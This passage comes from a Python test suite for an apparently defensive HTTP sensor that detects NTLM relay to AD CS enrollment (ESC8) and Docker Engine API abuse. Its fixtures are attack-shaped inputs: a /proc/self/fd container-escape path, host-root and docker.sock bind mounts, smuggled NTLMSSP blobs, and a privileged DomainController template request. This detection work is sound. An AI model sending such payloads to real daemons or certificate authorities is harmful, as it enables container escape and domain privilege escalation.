    check("ntlmssp: an offset past the blob yields no string",
          hw.parse_ntlmssp(bytes(far)).get("username") is None)

    # --- the challenge-response bytes never leave the parser ---
    secret = b"\xDE\xAD\xBE\xEF" * 6
    got = hw.parse_ntlmssp(_ntlm_type3(nt=secret))
    check("ntlmssp: the NT response is digested, not carried",
          got.get("nt_response_digest", "").startswith("sha256:"))
    check("ntlmssp: no field holds the raw NT response",
          not any(isinstance(v, (bytes, bytearray)) and secret in v
                  for v in got.values()))


def test_adcs_header_extraction():
    # Both schemes that can carry a blob, and nothing else.
    check("adcs: an NTLM scheme is read",
          len(hw.adcs_ntlm_from_headers([_auth(_ntlm_type3())])) == 1)
    check("adcs: a Negotiate scheme is read",
          len(hw.adcs_ntlm_from_headers(
              [_auth(_ntlm_type3(), b"Negotiate")])) == 1)
    check("adcs: the scheme is matched case-insensitively",
          len(hw.adcs_ntlm_from_headers(
              [_auth(_ntlm_type3(), b"ntlm")])) == 1)
    check("adcs: Basic is not an NTLM carrier",
          hw.adcs_ntlm_from_headers([b"Basic QWxhZGRpbjpvcGVu"]) == [])
    check("adcs: Bearer is not an NTLM carrier",
          hw.adcs_ntlm_from_headers([b"Bearer abc.def.ghi"]) == [])
    check("adcs: a scheme with no token is skipped",
          hw.adcs_ntlm_from_headers([b"NTLM"]) == [])
    check("adcs: a scheme with empty token is skipped",
          hw.adcs_ntlm_from_headers([b"NTLM   "]) == [])
    check("adcs: non-base64 is skipped rather than raising",
          hw.adcs_ntlm_from_headers([b"NTLM !!!!not base64!!!!"]) == [])
    check("adcs: valid base64 that is not NTLMSSP is skipped",
          hw.adcs_ntlm_from_headers([b"NTLM QWxhZGRpbjpvcGVuIHNlc2FtZQ=="])
          == [])

    # The scheme gate is load-bearing and is NOT redundant with the
    # signature search. A header carrying a real NTLMSSP blob under a
    # scheme IIS does not treat as NTLM must not be read as an
    # authentication: Basic credentials are attacker-chosen bytes, so
    # anyone can put an NTLMSSP message in them, and a sensor that
    # believed it would report an ESC8 landing that the CA never saw.
    # Found by the bite tier - dropping the scheme gate escaped every
    # test here until this case existed, because the ordinary Basic
    # fixtures decode to text with no signature in them.
    import base64 as _b64
    smuggled = _b64.b64encode(_ntlm_type3())
    for scheme in (b"Basic", b"Bearer", b"Digest", b"Kerberos"):
        check(f"adcs: an NTLMSSP blob under {scheme.decode()} is not NTLM",
              hw.adcs_ntlm_from_headers([scheme + b" " + smuggled]) == [])
    check("adcs: and the same blob under NTLM still is",
          len(hw.adcs_ntlm_from_headers([b"NTLM " + smuggled])) == 1)
    # Through the rule, which is where it would have mattered.
    check("100: a smuggled blob under Basic raises no ESC8 finding",
          "HTTP-100" not in codes(_esc8(auth=[b"Basic " + smuggled])))

    # SPNEGO: the same message inside a GSS-API wrapper. The signature is
    # found by scanning, so an unparsed DER prefix must not hide it.
    import base64
    wrapped = b"\x60\x48\x06\x06\x2b\x06\x01\x05\x05\x02" + _ntlm_type3()
    got = hw.adcs_ntlm_from_headers(
        [b"Negotiate " + base64.b64encode(wrapped)])
    check("adcs: an SPNEGO-wrapped Type 3 is found", len(got) == 1)
    check("adcs: and the wrapping is recorded",
          got[0][1]["spnego_wrapped"] is True)
    check("adcs: a bare blob is not marked wrapped",
          hw.adcs_ntlm_from_headers(
              [_auth(_ntlm_type3())])[0][1]["spnego_wrapped"] is False)


def test_adcs_path_routing():
    r = hw.adcs_request_path
    check("adcs path: lowercased", r(b"/CertSrv/CertFnsh.asp")
          == b"/certsrv/certfnsh.asp")
    check("adcs path: percent-decoded like IIS",
          r(b"/certsrv/cert%66nsh.asp") == b"/certsrv/certfnsh.asp")
    check("adcs path: the query string is cut",
          r(b"/certsrv/certfnsh.asp?x=/certsrv/other")
          == b"/certsrv/certfnsh.asp")
    check("adcs path: a fragment is cut",
          r(b"/certsrv/certfnsh.asp#frag") == b"/certsrv/certfnsh.asp")
    check("adcs path: absolute-form targets lose the authority",
          r(b"http://ca01/certsrv/certfnsh.asp")
          == b"/certsrv/certfnsh.asp")
    check("adcs path: an empty target is empty", r(None) == b"" and r(b"") == b"")

    # A query parameter naming the endpoint must not decide the rule.
    check("adcs: a query string naming certfnsh does not arm the rule",
          codes(_esc8(path=b"/other.aspx?next=/certsrv/certfnsh.asp")) == [])
    # And the prefix must end at a path boundary.
    check("adcs: /certsrvfoo is a different application",
          codes(_esc8(path=b"/certsrvfoo/certfnsh.asp")) == [])
    check("adcs: /certsrv itself is in scope",
          "HTTP-102" in codes(_esc8(path=b"/certsrv")))
    check("adcs: /certsrv/ is in scope",
          "HTTP-102" in codes(_esc8(path=b"/certsrv/")))
    check("adcs: an unrelated path is wholly silent",
          codes(_esc8(path=b"/owa/auth.owa")) == [])


def test_adcs_esc8_grading():
    # --- critical: the full landing ---
    f = _esc8()
    check("100: the full landing is critical",
          [x for x in f if x.code == "HTTP-100"][0].severity == hw.CRITICAL)
    hit = [x for x in f if x.code == "HTTP-100"][0]
    check("100: the grade names the submission", hit.evidence["grade"]
          == "type3_submission")
    check("100: the account is readable", hit.evidence["account"] == "DC01$")
    check("100: the domain is readable",
          hit.evidence["account_domain"] == "CORP")
    check("100: the submission is marked observed",
          hit.evidence["submission_observed"] is True)
    check("100: the CSR armor is recorded",
          hit.evidence["csr_armor"] == "pem_certificate_request")
    check("100: the mode is recorded",
          hit.evidence["submission_mode"] == "newreq")

    # --- high: submission endpoint, no body seen ---
    nb = [x for x in _esc8(body=b"", ctype=b"") if x.code == "HTTP-100"][0]
    check("100: no observed body downgrades to high",
          nb.severity == hw.HIGH)
    check("100: and the grade says why",
          nb.evidence["grade"] == "type3_submission_endpoint_no_body")

    # A truncated body must not be read as "no submission" silently.
    tr = [x for x in _esc8(visible=False) if x.code == "HTTP-100"][0]
    check("100: a truncated body does not reach critical",
          tr.severity == hw.HIGH)

    # --- high: a Type 3 to another certsrv path ---
    other = [x for x in _esc8(path=b"/certsrv/certrqxt.asp", method=b"GET",
                              body=b"", ctype=b"")
             if x.code == "HTTP-100"][0]
    check("100: another certsrv path is high",
          other.severity == hw.HIGH)
    check("100: and is graded as such",
          other.evidence["grade"] == "type3_other_certsrv_path")
    check("100: the template page is flagged",
          other.evidence["template_page"] is True)

    # --- high: Type 1 negotiation only ---
    t1 = [x for x in _esc8(auth=[_auth(_ntlm_type1())], body=b"", ctype=b"")
          if x.code == "HTTP-100"][0]
    check("100: a Type 1 is high, not critical", t1.severity == hw.HIGH)
    check("100: and is graded as negotiation",
          t1.evidence["grade"] == "type1_negotiation")

    # --- a POST to the submit path by GET cannot be the landing ---
    getsub = [x for x in _esc8(method=b"GET") if x.code == "HTTP-100"][0]
    check("100: the submission endpoint reached by GET is not critical",
          getsub.severity == hw.HIGH)

    # --- the method is compared case-insensitively ---
    check("100: a lowercase post still reaches critical",
          [x for x in _esc8(method=b"post")
           if x.code == "HTTP-100"][0].severity == hw.CRITICAL)


def test_adcs_esc8_silence():
    # No NTLM at all: posture only, never an attack finding.
    only = codes(_esc8(auth=[]))
    check("adcs: with no NTLM only the posture code fires",
          only == ["HTTP-102"])
    check("adcs: Basic auth to certsrv raises no ESC8 finding",
          codes(_esc8(auth=[b"Basic QWxhZGRpbjpvcGVuIHNlc2FtZQ=="]))
          == ["HTTP-102"])

    # A null session is not a relayed account.
    anon = codes(_esc8(auth=[_auth(_ntlm_type3(nt=b"", lm=b""))]))
    check("100: an anonymous Type 3 raises no finding",
          "HTTP-100" not in anon)
    st = {}
    _esc8(auth=[_auth(_ntlm_type3(nt=b"", lm=b""))], stats=st)
    check("100: and it is counted instead",
          st.get("adcs_anonymous_type3") == 1)

    # A Type 2 cannot appear in a request direction.
    check("100: a Type 2 in a request raises no finding",
          "HTTP-100" not in codes(_esc8(auth=[_auth(_ntlm_type2())])))

    # The allowlist: a declared-legitimate account stands the rule down.
    cfg = hw.WatchConfig(adcs_enroll_allow=frozenset({"corp\\svc_enroll"}))
    allowed = _esc8(auth=[_auth(_ntlm_type3(user="svc_enroll"))], cfg=cfg)
    check("100: an allowlisted DOMAIN\\user is silent",
          "HTTP-100" not in codes(allowed))
    check("100: and so is its template claim",
          "HTTP-101" not in codes(allowed))
    check("100: the posture finding survives the allowlist",
          "HTTP-102" in codes(allowed))
    bare = hw.WatchConfig(adcs_enroll_allow=frozenset({"svc_enroll"}))
    check("100: a bare allowlisted user is silent",
          "HTTP-100" not in codes(
              _esc8(auth=[_auth(_ntlm_type3(user="svc_enroll"))], cfg=bare)))
    check("100: the allowlist is case-insensitive",
          "HTTP-100" not in codes(
              _esc8(auth=[_auth(_ntlm_type3(user="SVC_Enroll"))], cfg=bare)))
    check("100: a non-allowlisted account still fires",
          "HTTP-100" in codes(
              _esc8(auth=[_auth(_ntlm_type3(user="other"))], cfg=bare)))
    check("100: an empty allowlist silences nothing",
          "HTTP-100" in codes(_esc8()))
    st2 = {}
    _esc8(auth=[_auth(_ntlm_type3(user="svc_enroll"))], cfg=bare, stats=st2)
    check("100: an allowlist hit is counted",
          st2.get("adcs_allowlisted_account") == 1)


def test_adcs_template_claim():
    def tpl(**kw):
        f = _esc8(body=_adcs_body(**kw))
        return [x for x in f if x.code == "HTTP-101"]

    check("101: a DC template is claimed", len(tpl()) == 1)
    check("101: the template name is reported",
          tpl()[0].evidence["template"] == "DomainController")
    check("101: it is critical", tpl()[0].severity == hw.CRITICAL)
    for name in ("DomainControllerAuthentication", "KerberosAuthentication",
                 "Machine", "SubCA"):
        check(f"101: {name} is privileged", len(tpl(template=name)) == 1)
    check("101: the template value is matched case-insensitively",
          len(tpl(template="domaincontroller")) == 1)
    check("101: an ordinary template is silent",
          tpl(template="User") == [])
    st = {}
    _esc8(body=_adcs_body(template="User"), stats=st)
    check("101: and an ordinary template is counted",
          st.get("adcs_template_claims") == 1)

    # The separator is a COLON, measured against Certipy. An '=' is the
    # preflight's assumed form and must NOT match, or the rule would be
    # keyed on a shape the tool does not send.
    import urllib.parse
    eq_body = urllib.parse.urlencode({
        "Mode": "newreq", "CertAttrib": "CertificateTemplate=DomainController",
        "CertRequest": "-----BEGIN CERTIFICATE REQUEST-----\nX\n"}).encode()
    check("101: an '=' separator is not the wire form",
          [x for x in _esc8(body=eq_body) if x.code == "HTTP-101"] == [])

    # Attributes are newline-separated and may be several.
    multi = tpl(extra_attrs=["SAN:upn=admin@corp.local"])
    check("101: a template beside another attribute is still found",
          len(multi) == 1)
    check("101: CRLF separators work too",
          len(tpl(extra_attrs=["SAN:upn=a@b"], sep="\r\n")) == 1)
    check("101: a template listed after another attribute is found",
          len([x for x in _esc8(body=_adcs_body(
              template=None, extra_attrs=["SAN:upn=a@b",
                                          "CertificateTemplate:SubCA"]))
               if x.code == "HTTP-101"]) == 1)

    # The attribute NAME is matched case-insensitively: MS-WCCE does not
    # settle the CA's comparison, and the finding is worded as a claim.
    check("101: the attribute name is matched case-insensitively",
          len(tpl(attr_name="CERTIFICATETEMPLATE")) == 1)
    check("101: an unrelated attribute name is not a template",
          tpl(attr_name="NotATemplate") == [])
    check("101: an empty template value is not a claim",
          tpl(template="") == [])
    check("101: a nameless attribute line is skipped",
          [x for x in _esc8(body=_adcs_body(
              template=None, extra_attrs=["justtext"]))
           if x.code == "HTTP-101"] == [])

    # The configurable list extends rather than replaces.
    cfg = hw.WatchConfig(
        adcs_privileged_templates=hw.adcs_template_config(["OurDCTemplate"]))
    check("101: an operator-named template is privileged",
          len([x for x in _esc8(body=_adcs_body(template="OurDCTemplate"),
                                cfg=cfg) if x.code == "HTTP-101"]) == 1)
    check("101: and the built-ins still are",
          len([x for x in _esc8(body=_adcs_body(template="SubCA"), cfg=cfg)
               if x.code == "HTTP-101"]) == 1)
    check("config: the template list extends the defaults",
          set(hw.ADCS_PRIVILEGED_TEMPLATES)
          <= set(hw.adcs_template_config(["x"])))
    check("config: blank template names are dropped",
          hw.adcs_template_config(["", "   "])
          == hw.ADCS_PRIVILEGED_TEMPLATES)
    check("config: a duplicate name is not added twice",
          hw.adcs_template_config(["SubCA"])
          == hw.ADCS_PRIVILEGED_TEMPLATES)

    # A template claim needs a readable body: no body, no claim.
    check("101: a non-urlencoded body yields no claim",
          [x for x in _esc8(ctype=b"text/plain") if x.code == "HTTP-101"] == [])
    check("101: a truncated body yields no claim",
          [x for x in _esc8(visible=False) if x.code == "HTTP-101"] == [])


def test_adcs_submission_fields():
    sf = hw.adcs_submission_fields
    got = sf(_adcs_body())
    check("adcs fields: the mode is read", got["mode"] == "newreq")
    check("adcs fields: the CSR is seen", got["csr_present"] is True)
    check("adcs fields: PEM armor is identified",
          got["csr_armor"] == "pem_certificate_request")
    check("adcs fields: the NEW armor variant is identified",
          sf(b"CertRequest=" + __import__("urllib.parse", fromlist=["x"])
             .quote("-----BEGIN NEW CERTIFICATE REQUEST-----\nX\n").encode()
             )["csr_armor"] == "pem_new_certificate_request")
    check("adcs fields: an unarmored request still counts",
          sf(b"CertRequest=MIIBdeadbeef")["csr_armor"] == "unarmored")
    check("adcs fields: an empty CertRequest is not a submission",
          sf(b"CertRequest=&Mode=newreq")["csr_present"] is False)
    check("adcs fields: a missing CertRequest is not a submission",
          sf(b"Mode=newreq")["csr_present"] is False)
    check("adcs fields: field names are case-insensitive",
          sf(b"certrequest=MIIB&mode=newreq")["mode"] == "newreq")
    check("adcs fields: a duplicate field is last-wins",
          sf(b"Mode=a&Mode=newreq")["mode"] == "newreq")

    # A form-urlencoded body splits on '&' and nothing else. A ';' is one
    # field's bytes, not a separator, so a body that smuggles CertAttrib
    # behind a semicolon must yield NO attribute field - otherwise
    # HTTP-101 reports a privileged template the CA never parsed, at
    # critical severity.
    semi = sf(b"Mode=newreq;CertAttrib=CertificateTemplate:DomainController")
    check("adcs fields: ';' is not a field separator",
          semi["attrib"] is None)
    check("adcs fields: the whole run lands in the one field it belongs to",
          semi["mode"].startswith("newreq;"))
    check("101: a semicolon-smuggled template raises no claim",
          [x for x in _esc8(
              body=b"Mode=newreq;CertAttrib=CertificateTemplate"
                   b":DomainController&CertRequest=MIIB")
           if x.code == "HTTP-101"] == [])
    check("adcs fields: the CSR body itself is never returned",
          "CERTIFICATE" not in repr(got.get("csr_armor"))
          and not any(isinstance(v, bytes) and b"MIIBde" in v
                      for v in got.values()))

    # The attribute splitter.
    at = hw.adcs_attributes
    check("adcs attrs: a colon pair splits",
          at(b"CertificateTemplate:User")
          == [(b"certificatetemplate", b"User")])
    check("adcs attrs: the value keeps its case",
          at(b"CertificateTemplate:DomainController")[0][1]
          == b"DomainController")
    check("adcs attrs: a value containing a colon keeps the remainder",
          at(b"SAN:upn=a:b")[0][1] == b"upn=a:b")
    check("adcs attrs: None is empty", at(None) == [])
    check("adcs attrs: blank lines are skipped",
          at(b"\n\nCertificateTemplate:User\n\n")
          == [(b"certificatetemplate", b"User")])


def test_adcs_evidence_hygiene():
    """The challenge-response bytes must not reach a finding, ever."""
    import json
    secret = b"\xC0\xFF\xEE\x11" * 6
    f = _esc8(auth=[_auth(_ntlm_type3(nt=secret))])
    blob = json.dumps([hw.finding_record(x) for x in f], default=repr)
    check("adcs hygiene: the NT response does not appear in a finding",
          secret.hex() not in blob.lower()
          and repr(secret)[2:-1] not in blob)
    check("adcs hygiene: a digest is carried instead",
          any(x.evidence.get("nt_response_digest", "").startswith("sha256:")
              for x in f if x.code == "HTTP-100"))
    check("adcs hygiene: the CSR bytes do not appear in a finding",
          "MIIBde" not in blob)
    check("adcs hygiene: every finding is JSON-serialisable",
          isinstance(blob, str))
    check("adcs hygiene: the posture finding names no account",
          all("account" not in x.evidence
              for x in f if x.code == "HTTP-102"))


def test_adcs_posture_dedup():
    """HTTP-102 is one per server:port, not one per request or per client."""
    req = (b"GET /certsrv/ HTTP/1.1\r\nHost: ca01\r\n\r\n")
    w = hw.HttpWatch()
    first = w.feed("a", "10.0.0.1", "10.0.0.9", 80, req, True, now=1.0)
    check("102: the posture finding fires on a bare certsrv GET",
          "HTTP-102" in codes(first))
    again = w.feed("b", "10.0.0.1", "10.0.0.9", 80, req, True, now=2.0)
    check("102: a second request on the same server is suppressed",
          "HTTP-102" not in codes(again))
    # A different CLIENT against the same CA is the same server claim.
    third = w.feed("c", "10.0.0.2", "10.0.0.9", 80, req, True, now=3.0)
    check("102: another client against the same CA is still suppressed",
          "HTTP-102" not in codes(third))
    # A different server is a different claim.
    other = w.feed("d", "10.0.0.1", "10.0.0.8", 80, req, True, now=4.0)
    check("102: another CA reports separately", "HTTP-102" in codes(other))
    # HTTP-048 must not share HTTP-102's bucket.
    check("102: the posture codes are keyed apart",
          hw.POSTURE_DEDUP_CODES == {"HTTP-048", "HTTP-102", "HTTP-103",
                                     "HTTP-132", "HTTP-134"})


def test_adcs_end_to_end():
    """The whole ESC8 landing through the HTTP/1 pipeline."""
    import base64
    body = _adcs_body()
    req = (b"POST /certsrv/certfnsh.asp HTTP/1.1\r\n"
           b"Host: ca01.corp.local\r\n"
           b"Authorization: NTLM " + base64.b64encode(_ntlm_type3()) + b"\r\n"
           b"Content-Type: application/x-www-form-urlencoded\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)
    w = hw.HttpWatch()
    got = w.feed("a", "10.0.0.5", "10.0.0.9", 80, req, True, now=1.0)
    c = codes(got)
    check("esc8 e2e: all three codes fire together",
          {"HTTP-100", "HTTP-101", "HTTP-102"} <= set(c))
    check("esc8 e2e: the landing is critical",
          [x for x in got if x.code == "HTTP-100"][0].severity
          == hw.CRITICAL)
    check("esc8 e2e: the account survives the pipeline",
          [x for x in got if x.code == "HTTP-100"][0].evidence["account"]
          == "DC01$")
    check("esc8 e2e: the template survives the pipeline",
          [x for x in got if x.code == "HTTP-101"][0].evidence["template"]
          == "DomainController")
    check("esc8 e2e: the host is recorded",
          [x for x in got if x.code == "HTTP-100"][0].evidence["host"]
          == "ca01.corp.local")
    check("esc8 e2e: the transport is recorded",
          [x for x in got if x.code == "HTTP-100"][0].evidence["transport"]
          == "http/1.1")

    # A clean Kerberos enrollment is the control: Negotiate carrying a
    # Kerberos AP-REQ, not NTLMSSP. Posture only, no attack finding.
    krb = (b"POST /certsrv/certfnsh.asp HTTP/1.1\r\n"
           b"Host: ca01.corp.local\r\n"
           b"Authorization: Negotiate YIIGxgYGKwYBBQUCoIIGujCCBra\r\n"
           b"Content-Type: application/x-www-form-urlencoded\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)
    w2 = hw.HttpWatch()
    kc = codes(w2.feed("a", "10.0.0.5", "10.0.0.9", 80, krb, True, now=1.0))
    check("esc8 e2e: a Kerberos enrollment raises no ESC8 attack finding",
          "HTTP-100" not in kc and "HTTP-101" not in kc)


def test_adcs_h2c():
    """HTTP-100 and HTTP-102 ride :path and Authorization, so h2c is free."""
    import base64

    def h2(path, auth=None, method=b"POST"):
        hdrs = [(b":method", method), (b":path", path),
                (b":authority", b"ca01.corp.local")]
        if auth:
            hdrs.append((b"authorization", auth))
        return hw.check_adcs_esc8_fields(
            path, method, [auth] if auth else [], body=b"", body_ctype=b"",
            body_visible=False, host=b"ca01.corp.local",
            cfg=hw.WATCH_DEFAULTS, stats=None, transport="h2c")

    got = h2(b"/certsrv/certfnsh.asp", _auth(_ntlm_type3()))
    check("adcs h2c: the Type 3 is seen over h2c",
          "HTTP-100" in codes(got))
    check("adcs h2c: the transport is recorded",
          [x for x in got if x.code == "HTTP-100"][0].evidence["transport"]
          == "h2c")
    check("adcs h2c: with no body it cannot reach critical",
          [x for x in got if x.code == "HTTP-100"][0].severity == hw.HIGH)
    check("adcs h2c: HTTP-101 needs a body and does not fire",
          "HTTP-101" not in codes(got))
    check("adcs h2c: posture still fires", "HTTP-102" in codes(got))
    check("adcs h2c: an unrelated path is silent",
          codes(h2(b"/favicon.ico", _auth(_ntlm_type3()))) == [])


# ---------------------------------------------------------------------------
# HTTP-103..107: Docker Engine API over cleartext
# ---------------------------------------------------------------------------

DOCKER_JSON = b"application/json"


def _dk_triad(version=b"26.1.4", extra=b""):
    return (b"HTTP/1.1 200 OK\r\nServer: Docker/" + version + b" (linux)\r\n"
            b"Api-Version: 1.45\r\nOstype: linux\r\n" + extra
            + b"Content-Length: 0\r\n\r\n")


def _dk_req(target=b"/v1.45/containers/create", method=b"POST", body=b"",
            ctype=DOCKER_JSON, chunked=False, extra=b""):
    head = method + b" " + target + b" HTTP/1.1\r\nHost: dockerhost\r\n"
    if ctype:
        head += b"Content-Type: " + ctype + b"\r\n"
    head += extra
    if chunked:
        framed = b"%x\r\n%s\r\n0\r\n\r\n" % (len(body), body) if body \
            else b"0\r\n\r\n"
        return head + b"Transfer-Encoding: chunked\r\n\r\n" + framed
    return (head + b"Content-Length: " + str(len(body)).encode()
            + b"\r\n\r\n" + body)


def _dk_body(**kw):
    import json as _json
    return _json.dumps(kw).encode()


def _dk_run(messages, port=2375, cfg=None):
    """Feed a sequence of (payload, from_client) to one analyzer."""
    w = hw.HttpWatch(cfg=cfg or hw.WATCH_DEFAULTS)
    out = []
    for i, (payload, from_client) in enumerate(messages):
        out.extend(w.feed("dk%d" % i, "10.0.0.5", "10.0.0.9", port,
                          payload, from_client, now=1.0 + i))
    return out, w


def _dk_armed(request, port=2375, cfg=None, version=b"26.1.4"):
    return _dk_run([(_dk_triad(version), False), (request, True)],
                   port=port, cfg=cfg)


DOCKER_ATTACK_CODES = ("HTTP-104", "HTTP-105", "HTTP-106", "HTTP-107")


def _dk_armory():
    """An armory with one server already armed by a response triad."""
    a = hw.DockerArmory()
    a.arm("10.0.0.9:2375", "response_triad", (26, 1, 4))
    return a


def _dk_quiet(out):
    """The Docker ATTACK codes a run produced.

    HTTP-103 is deliberately not counted: arming a server is a correct
    posture finding and is expected in every armed run, so a negative test
    asserts that no attack code fired rather than that nothing did.
    """
    return [c for c in codes(out) if c in DOCKER_ATTACK_CODES]


def test_docker_fold():
    f = hw.docker_fold
    check("docker fold: ascii folds to upper", f("workingdir") == "WORKINGDIR")
    check("docker fold: mixed case folds", f("WoRkInGdIr") == "WORKINGDIR")
    # The two runes that Go's foldRune maps into ASCII, and only those. The
    # set was enumerated across all of Unicode, so this is a closed list.
    check("docker fold: U+212A KELVIN folds to K",
          f("WorKingdir") == "WORKINGDIR")
    check("docker fold: U+017F LONG S folds to S",
          f("Bindſ") == "BINDS")
    # And nothing else does. U+0131 DOTLESS I is the measured counter-example:
    # a parser that folded every lookalike would over-match here.
    check("docker fold: U+0131 DOTLESS I does NOT fold to i",
          f("workıngdir") != "WORKINGDIR")
    check("docker fold: U+0131 is left as itself",
          f("workıngdir") == "WORKıNGDIR")
    check("docker fold: a Cyrillic lookalike does not fold",
          f("АBC") != "ABC")
    check("docker fold: the fold table holds exactly two runes",
          set(hw.DOCKER_FOLD_RUNES) == {0x212A, 0x017F})


def test_docker_json_decode():
    d = hw.docker_json_decode
    val, err = d(b'{"WorkingDir":"/app"}')
    check("docker decode: a clean object decodes", val == {"WorkingDir": "/app"}
          and err is None)
    # Python and Go agree: the last of two identical keys wins.
    val, err = d(b'{"WorkingDir":"/app","WorkingDir":"/proc/self/fd/7"}')
    check("docker decode: last duplicate key wins",
          val["WorkingDir"] == "/proc/self/fd/7")
    # Escapes are decoded, so a byte match on the raw body would miss these.
    val, _ = d(rb'{"WorkingDir":"\/proc\/self\/fd\/7"}')
    check("docker decode: escaped solidus decodes",
          val["WorkingDir"] == "/proc/self/fd/7")
    val, _ = d(rb'{"WorkingDir":"/proc/self/fd/7"}')
    check("docker decode: \\u escapes decode",
          val["WorkingDir"] == "/proc/self/fd/7")
    # moby's dec.More(): content after the first value is a 400.
    val, err = d(b'{"a":1} {"b":2}')
    check("docker decode: trailing content is the daemon's 400",
          err == "unexpected_content_after_json")
    check("docker decode: and the first value is still returned",
          val == {"a": 1})
    val, err = d(b'{"WorkingDir":')
    check("docker decode: a truncated body is a decode error",
          err and err.startswith("decode_error"))
    val, err = d(b'{"a":1,}')
    check("docker decode: a trailing comma is a decode error",
          err and err.startswith("decode_error"))
    check("docker decode: leading whitespace is fine",
          d(b'  \t\n{"a":1}')[1] is None)


def test_docker_go_field():
    g = hw.docker_go_field
    check("docker field: exact match", g({"WorkingDir": "/a"}, "WorkingDir")
          == ("/a", True))
    check("docker field: case-insensitive", g({"workingdir": "/a"},
                                              "WorkingDir") == ("/a", True))
    check("docker field: Kelvin key matches",
          g({"WorKingdir": "/a"}, "WorkingDir") == ("/a", True))
    check("docker field: absent reports not present",
          g({"Other": 1}, "WorkingDir") == (None, False))
    check("docker field: a non-dict is not present",
          g(["x"], "WorkingDir") == (None, False))
    # Go walks the object's keys in order and assigns each to the field it
    # maps to, so a LATER case-variant key overwrites an earlier exact one.
    # Measured: this body decodes to the second value.
    check("docker field: a later case-variant wins over an earlier exact",
          g({"WorkingDir": "/app", "workingdir": "/proc/self/fd/7"},
            "WorkingDir") == ("/proc/self/fd/7", True))
    check("docker field: and the order is document order, not sorted",
          g({"workingdir": "/proc/self/fd/7", "WorkingDir": "/app"},
            "WorkingDir") == ("/app", True))

    t = hw.docker_go_typed
    check("docker typed: a bool reads", t({"Privileged": True},
                                          "Privileged", bool) == (True, None))
    check("docker typed: a string where a bool belongs is a type error",
          t({"Privileged": "yes"}, "Privileged", bool)[1] is not None)
    check("docker typed: a number where a bool belongs is a type error",
          t({"Privileged": 1}, "Privileged", bool)[1] is not None)
    check("docker typed: a number where a string belongs is a type error",
          t({"WorkingDir": 42}, "WorkingDir", str)[1] is not None)
    check("docker typed: an object where an array belongs is a type error",
          t({"Binds": {}}, "Binds", list)[1] is not None)
    check("docker typed: null is absent, not a type error",
          t({"HostConfig": None}, "HostConfig", dict) == (None, None))


def test_docker_proc_fd_reference():
    r = hw.docker_proc_fd_reference
    check("105: the plain leaked descriptor",
          r("/proc/self/fd/7") == "/proc/self/fd/7")
    # THE load-bearing case. path.Clean turns this into "/proc", so a
    # cleaned-containment test - which the preflight asked for - drops the
    # canonical Leaky Vessels escape. Matching on the REFERENCE keeps it.
    check("105: the escape payload with a .. walk is caught",
          r("/proc/self/fd/7/../../..") == "/proc/self/fd/7")
    check("105: a deeper .. walk is caught",
          r("/proc/self/fd/7/../../../../../..") == "/proc/self/fd/7")
    check("105: harmless syntax is normalised",
          r("//proc/self/fd/7") == "/proc/self/fd/7"
          and r("/proc/./self/fd/7") == "/proc/self/fd/7"
          and r("/proc/self//fd//7") == "/proc/self/fd/7"
          and r("/proc/self/fd/7/") == "/proc/self/fd/7")
    check("105: a subdirectory under the descriptor is caught",
          r("/proc/self/fd/7/subdir") == "/proc/self/fd/7")
    check("105: a multi-digit descriptor is caught",
          r("/proc/self/fd/1024") == "/proc/self/fd/1024")
    check("105: a zero-padded descriptor is caught",
          r("/proc/self/fd/07") == "/proc/self/fd/07")
    check("105: /proc/thread-self/fd is the same descriptor by another name",
          r("/proc/thread-self/fd/3") == "/proc/thread-self/fd/3")
    # Negatives.
    check("105: the fd directory itself is not a descriptor",
          r("/proc/self/fd") is None)
    check("105: a non-numeric descriptor is not one",
          r("/proc/self/fd/x") is None)
    check("105: a lookalike directory does not match",
          r("/proc/self/fdx/7") is None)
    check("105: another process's fd is out of scope",
          r("/proc/1/fd/7") is None)
    # Linux paths are case-sensitive, so the upper-case spelling names
    # nothing and must not be reported.
    check("105: an upper-case path names nothing on Linux",
          r("/PROC/SELF/FD/7") is None)
    check("105: a relative path cannot name the host's /proc",
          r("proc/self/fd/7") is None)
    check("105: an ordinary working directory is silent",
          r("/app") is None and r("/usr/src/app") is None)
    check("105: empty and None are silent", r("") is None and r(None) is None)


def test_docker_host_paths():
    b = hw.docker_bind_host_side
    check("104: the host side of a bind is before the first colon",
          b("/:/host:ro") == "/")
    check("104: a socket bind reads its host side",
          b("/var/run/docker.sock:/var/run/docker.sock") == "/var/run/docker.sock")
    check("104: a named volume has no host side", b("myvol") is None)
    d = hw.docker_dangerous_host_path
    check("104: the host root is a takeover", d("/") == "host_root")
    check("104: a normalised host root too", d("//") == "host_root"
          and d("/.") == "host_root")
    check("104: /var/run/docker.sock is the daemon socket",
          d("/var/run/docker.sock") == "docker_socket")
    check("104: /run/docker.sock is the same socket",
          d("/run/docker.sock") == "docker_socket")
    check("104: an ordinary host path is not a takeover",
          d("/srv/data") is None and d("/var/run/other.sock") is None)
    check("104: a relative source is not a host path", d("app") is None)


def test_docker_canonical_host():
    c = hw.docker_canonical_host
    # The arming key: two spellings of one address must arm one server.
    check("docker key: a compressed v6 literal is canonical",
          c("2001:db8::1") == "2001:db8::1")
    check("docker key: leading zeros and zero runs canonicalise",
          c("2001:0db8:0:0::1") == "2001:db8::1")
    check("docker key: a fully expanded literal canonicalises",
          c("2001:0db8:0000:0000:0000:0000:0000:0001") == "2001:db8::1")
    check("docker key: brackets are stripped",
          c("[2001:db8::1]") == "2001:db8::1")
    check("docker key: loopback", c("::1") == "::1")
    check("docker key: all zeros", c("::") == "::")
    check("docker key: upper-case hex lowercases",
          c("2001:DB8::ABCD") == "2001:db8::abcd")
    check("docker key: a zone id is kept",
          c("fe80::1%eth0") == "fe80::1%eth0")
    check("docker key: an embedded v4 tail expands",
          c("::ffff:192.0.2.1") == "::ffff:c000:201")
    check("docker key: v4 passes through", c("10.0.0.9") == "10.0.0.9")
    check("docker key: a hostname lowercases", c("Docker.Local")
          == "docker.local")
    check("docker key: the key carries the port",
          hw.docker_server_key("2001:0db8::1", 2375) == "2001:db8::1:2375")
    check("docker key: two spellings give one key",
          hw.docker_server_key("2001:db8::1", 2375)
          == hw.docker_server_key("2001:0db8:0:0::1", 2375))


def test_docker_version_screen():
    v = hw.docker_parse_engine_version
    check("103: the engine version parses",
          v(b"Docker/26.1.4 (linux)") == (26, 1, 4))
    check("103: a two-part version pads",
          v(b"Docker/27.1 (linux)") == (27, 1, 0))
